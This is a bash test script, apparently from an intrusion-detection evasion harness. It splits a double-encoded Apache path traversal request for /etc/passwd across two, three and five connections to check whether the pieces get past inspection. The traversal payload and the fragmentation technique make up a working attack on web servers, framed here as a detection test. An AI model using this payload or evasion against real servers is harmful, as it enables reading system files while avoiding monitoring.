#!/bin/bash
set -u
DIR=test_cross_all
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache
start_relay

url_frags() {
    python3 - "$1" <<'PYEOF'
import sys
n = int(sys.argv[1])
t = "/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
per = len(t) // n
parts = [t[i*per:(i+1)*per] for i in range(n)]
parts[-1] = t[per*(n-1):]
for p in parts:
    print(p)
PYEOF
}

evasion "1. Diffusion across 2 connections (all-leak)"
IFS=$'\n' read -r -d '' -a f < <(url_frags 2) || true
cross_case a1_two_conn "${f[0]}" "${f[1]}"

evasion "2. Diffusion across 3 connections (all-leak)"
IFS=$'\n' read -r -d '' -a f < <(url_frags 3) || true
cross_case a2_three_conn "${f[0]}" "${f[1]}" "${f[2]}"

evasion "3. Diffusion across 5 connections (all-leak)"
IFS=$'\n' read -r -d '' -a f < <(url_frags 5) || true
cross_case a3_five_conn "${f[0]}" "${f[1]}" "${f[2]}" "${f[3]}" "${f[4]}"

finish